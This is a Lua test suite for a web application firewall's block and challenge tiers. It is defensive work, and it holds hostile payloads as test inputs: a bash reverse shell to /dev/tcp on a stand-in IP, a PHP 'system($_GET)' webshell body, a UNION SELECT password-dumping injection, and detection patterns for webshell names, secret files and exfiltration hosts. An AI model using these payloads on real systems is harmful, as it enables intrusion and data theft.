-- The tier review of 2026-12-28 (docs/waf-rules-ledger.md), as shipped: what became a block
-- with its ban held, and what stays a challenge.
local ngx_b64 = { ["PD9waHA="] = "<?php" }
_G.ngx = { now = function() return 1000 end, decode_base64 = function(s) return ngx_b64[s] end,
           log = function() end, ERR = 0, WARN = 1, INFO = 2 }
package.path = "configs/lua/?.lua;" .. package.path
local waf = require("cfm_waf")
local modes = require("cfm_waf_modes")

local fails = 0
local function check(cond, msg)
  if cond then return end
  fails = fails + 1
  io.stderr:write("FAIL: " .. msg .. "\n")
end

local CHROME = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0 Safari/537.36"
-- reason, action, rule of the headline; every hit's action by its rule
local function run(o)
  local h = { host = "www.example.gr", accept = "text/html", ["accept-language"] = "el",
              referer = "https://www.example.gr/", ["user-agent"] = o.ua or CHROME }
  if o.body then h["content-type"], h["content-length"] = o.ct or "application/x-www-form-urlencoded", tostring(#o.body) end
  for k, v in pairs(o.headers or {}) do h[k] = v or nil end
  local uri, args = o.uri or "/", o.args or ""
  local _, reason, _, action, hits, id = waf.check({ uri = uri, args = args, raw_uri = uri .. (args ~= "" and "?" .. args or ""),
    method = o.body and "POST" or "GET", host = "www.example.gr", ip = "192.0.2.7", headers = h, body = o.body or "",
    cookie = o.cookie or "" })
  local all = {}
  for _, x in ipairs(hits or {}) do all[x.waf_rule_id] = x.action end
  return reason, action, id, all
end
local function is(o, label, reason, id, action)
  local r, a, i = run(o)
  check(r and r:sub(1, #reason) == reason and i == id and a == action,
    label .. ": want " .. reason .. " / " .. id .. " / " .. action .. ", got " .. tostring(r) .. " / " .. tostring(i) .. " / " .. tostring(a))
end

-- What cfm-edge's engine finds: these rules have no Lua.
local FILES = { [".env"] = { 104, "ENV" }, ["shell.php"] = { 410, "PATH", "shell.php" }, ["adminer.php"] = { 410, "TOOL", "adminer.php" },
                ["ws.php"] = { 410, "TOOL", "ws.php" }, ["c99.php"] = { 413, "PATH", "c99.php" } }
-- 201's score of a script's or no User-Agent, by what it asks for
local SECRETS = { ["config.php"] = "URI_CONFIG_PHP", ["passwords.txt"] = "URI_CRED_FILE", [".env"] = "URI_ENV",
                  ["shop_db.sql.gz"] = "URI_SQL_DUMP" }
dofile("scripts/tests/waf_engine_stub.lua").says(function(e)
  local file, ua = e.uri:match("[^/]*$"), e.headers["user-agent"] or ""
  local list = { FILES[file] }
  local who = ua == "" and "UA_EMPTY" or ua:find("^python%-requests") and "UA_PY_REQUESTS"
  if who and SECRETS[file] then list[#list + 1] = { 201, who .. "+NO_ACCEPT+NO_REFERER+" .. SECRETS[file], nil, 7 }
  elseif who then list[#list + 1] = { 201, who .. "+NO_ACCEPT+NO_REFERER", nil, 4 } end
  if ua:sub(1, 1) == '"' then list[#list + 1] = { 202, "QUOTED" } end
  if e.query:find("UNION%20SELECT", 1, true) then list[#list + 1] = { 301, "SQLI" } end
  if e.query:find("/dev/tcp/", 1, true) then list[#list + 1] = { 322, "BASH_TCP" } end
  if e.query:find("\1", 1, true) then list[#list + 1] = { 601, "CTRL_CHARS" } end
  if e.query:find("rentry.co/", 1, true) then list[#list + 1] = { 702, "RENTRY" } end
  if e.query:find("transfer.sh/", 1, true) then list[#list + 1] = { 702, "TRANSFER_SH" } end
  if e.body:find("system($_GET", 1, true) then list[#list + 1] = { 404, "RAW_SYSTEM" } end
  if e.body:find("(9).(1)^", 1, true) then list[#list + 1] = { 439, "NUMERIC_XOR_OBFUSCATION" } end
  if e.body:find("rentry.co", 1, true) then list[#list + 1] = { 702, "RENTRY_BODY" } end
  return list
end)

-- Every new block's ban is held.
for _, id in ipairs({ 202, 334, 335, 336, 403, 404, 410, 439, 601, 702 }) do
  check(modes[id].hold == true, id .. "'s ban is held")
end

-- 201: a secret's path blocks with an empty or a script's User-Agent, the rest of its score
-- does not; a browser that asks for the same is not this rule's.
local bare = { accept = false, referer = false }
is({ uri = "/app/config.php", ua = "python-requests/2.31", headers = bare }, "201: a script and a configuration file",
   "WAF_BAD_UA:UA_PY_REQUESTS", 201, "block")
is({ uri = "/files/passwords.txt", ua = "", headers = bare }, "201: no User-Agent and a file of passwords", "WAF_BAD_UA:UA_EMPTY", 201, "block")
is({ uri = "/.env", ua = "", headers = bare }, "104 keeps what it names", "WAF_SECRET_FILE:", 104, "block")
is({ uri = "/contact", ua = "python-requests/2.31", headers = bare, body = "a=b" }, "201: a script's post",
   "WAF_BAD_UA:UA_PY_REQUESTS", 201, "challenge_v2")
check(select(4, run({ uri = "/app/config.php" }))[201] == nil, "201: a browser")
waf.set_rule("rule_bad_ua", "logonly")
is({ uri = "/app/config.php", ua = "", headers = bare }, "201 at logonly", "WAF_BAD_UA:UA_EMPTY", 201, "logonly")
waf.set_rule("rule_bad_ua", "challenge_v2")

-- 404: code that runs what the request says.
local SHELL = "a=<?php system($_GET['c']); ?>"
is({ uri = "/x", body = SHELL }, "404", "WAF_PHP_WEBSHELL_BODY:", 404, "block")
is({ uri = "/wp-admin/admin-ajax.php", body = SHELL }, "404: admin-ajax without a login", "WAF_PHP_WEBSHELL_BODY:", 404, "block")
local LOGIN = "a=1; wordpress_logged_in_0123=x"
is({ uri = "/wp-admin/admin-ajax.php", body = SHELL, cookie = LOGIN }, "404: an administrator's save",
   "WAF_PHP_WEBSHELL_BODY:", 404, "challenge_v2")
is({ uri = "/x", body = SHELL, cookie = LOGIN }, "404: the cookie anywhere else", "WAF_PHP_WEBSHELL_BODY:", 404, "block")
do
  local snippet = '{"name":"x","code":"eval($_POST[1]); system($_GET[2]);"}'
  local _, _, _, all = run({ uri = "/wp-json/code-snippets/v1/snippets", ct = "application/json", body = snippet })
  check(all[404] == nil and all[417] == nil, "404: Code Snippets saves code")
  _, _, _, all = run({ uri = "/wp-json/other/v1/snippets", ct = "application/json", body = snippet })
  check(all[404] == "block", "404: another route: " .. tostring(all[404]))
end

-- 410: a tool that owners install, and a gallery's API, stay a challenge.
is({ uri = "/x/shell.php" }, "410", "WAF_WEBSHELL:PATH:shell.php", 410, "block")
is({ uri = "/adminer.php" }, "410: adminer", "WAF_WEBSHELL:TOOL:adminer.php", 410, "challenge_v2")
is({ uri = "/gallery/ws.php" }, "410: ws.php", "WAF_WEBSHELL:TOOL:ws.php", 410, "challenge_v2")
for _, f in ipairs({ "adminer.php", "ws.php" }) do
  check(waf.is_high_risk_reason("WAF_WEBSHELL:TOOL:" .. f) == false, "410: " .. f .. " opens after the challenge")
  check(waf.post_clearance_action("challenge_v2", "WAF_WEBSHELL:TOOL:" .. f, "logonly", "block") == "logonly", f .. ", cleared")
end
check(waf.is_high_risk_reason("WAF_WEBSHELL:PATH:shell.php") == true, "410: a shell's name does not")
do -- what else the request carries is what a cleared client is judged by
  local r, a, id, all = run({ uri = "/adminer.php", args = "c=bash%20-i%20>%26%20/dev/tcp/192.0.2.9/9%200>%261" })
  check(id == 322 and a == "challenge_v2" and all[410] == "challenge_v2", "410 behind a payload: " .. tostring(r))
end
is({ uri = "/x/c99.php" }, "413 is as it was", "WAF_WEBSHELL:PATH:c99.php", 413, "block")

is({ uri = "/x", args = "a=\1\2" }, "601", "WAF_CTRL_CHARS", 601, "block")

-- 201 on a panel: a script that fetches a backup
for _, uri in ipairs({ "/cpsess123/getsqlbackup/shop_db.sql.gz", "/getbackup/backup-example.gr-12-28-2026.tar.gz" }) do
  local r, a = run({ uri = uri, ua = "", headers = bare })
  check(a ~= "block", "201: " .. uri .. ": " .. tostring(r) .. " " .. tostring(a))
end
do
  local _, _, _, a = waf.check({ uri = "/app/config.php", raw_uri = "/app/config.php", args = "", method = "GET", host = "www.example.gr",
    ip = "192.0.2.7", headers = { host = "www.example.gr" }, body = "", cookie = "", body_unread = true })
  check(a == "challenge_v2", "201 on a panel's port: " .. tostring(a))
end

-- 702: one host of the list, in the query
is({ uri = "/x", args = "u=https://rentry.co/abc/raw" }, "702: RENTRY", "WAF_C2:TUNNEL:RENTRY", 702, "block")
is({ uri = "/x", args = "u=https://transfer.sh/abc" }, "702: another", "WAF_C2:TUNNEL:TRANSFER_SH", 702, "challenge_v2")
is({ uri = "/forum/post", body = "message=my+notes+https%3A%2F%2Frentry.co%2Fabc" }, "702: a link in a post",
   "WAF_C2:TUNNEL:RENTRY_BODY", 702, "challenge_v2")

-- 439: a challenge, and a member who passed it posts the mathematics. It is recorded last, so a
-- high-risk challenge of the same request is what a cleared client is judged by.
do
  local XOR = "a=" .. ("(9).(1)^(5).(7)^"):rep(24)
  local r, a, id = run({ uri = "/forum/post", body = XOR })
  check(id == 439 and a == "challenge_v2", "439: " .. tostring(r) .. " " .. tostring(a))
  check(waf.is_high_risk_reason(r) == false, "439 after clearance: " .. tostring(r))
  check(waf.is_high_risk_reason("WAF_BACKDOOR:DECODE_CHAIN") == true, "the family's others are high-risk still")
  local _, _, first, all = run({ uri = "/x", args = "c=bash%20-i%20>%26%20/dev/tcp/192.0.2.9/9%200>%261", body = XOR })
  check(first == 322 and all[439] == "challenge_v2", "439 behind a payload: " .. tostring(first))
end

-- A held block takes no armed one's headline, and with it the ban.
do
  local SQLI = "id=1%20UNION%20SELECT%20username,password%20FROM%20users--"
  local _, a, id, all = run({ uri = "/x/shell.php", args = SQLI, ua = '"Mozilla/5.0"' })
  check(a == "block" and id == 301, "301 keeps the headline: " .. tostring(id))
  check(all[202] == "block" and all[410] == nil or all[410] == "block", "the held ones are behind it")
end

-- After clearance an armed challenge behind a held block is still what is banned for.
do
  local r, a, id = run({ uri = "/x", args = "c=bash%20-i%20>%26%20/dev/tcp/192.0.2.9/9%200>%261", ua = '"Mozilla/5.0"' })
  check(a == "block" and id == 202, "a held block heads it: " .. tostring(r))
  local function head(o)
    local _, _, _, _, hits, rid = waf.check(o)
    return waf.cleared_headline(hits, rid, "block"), waf.cleared_headline(hits, rid, "logonly")
  end
  local o = { uri = "/x", raw_uri = "/x", args = "c=bash%20-i%20>%26%20/dev/tcp/192.0.2.9/9%200>%261", method = "GET",
              host = "www.example.gr", ip = "192.0.2.7", headers = { ["user-agent"] = '"Mozilla/5.0"', accept = "*/*" }, body = "", cookie = "" }
  local h, lowered = head(o)
  check(h and h.waf_rule_id == 322, "322 heads a cleared client's: " .. tostring(h and h.waf_rule_id))
  check(lowered == nil, "not where the node only logs it")
  o.args = "c=1"
  check(head(o) == nil, "a held block alone stays")
  o.headers["user-agent"], o.args = "Mozilla/5.0", "id=1%20UNION%20SELECT%20username,password%20FROM%20users--"
  check(head(o) == nil, "an armed block stays")
end

if fails > 0 then
  io.stderr:write(fails .. " failure(s)\n")
  os.exit(1)
end
print("cfm_waf_tier_review_2026_12_29_test: OK")
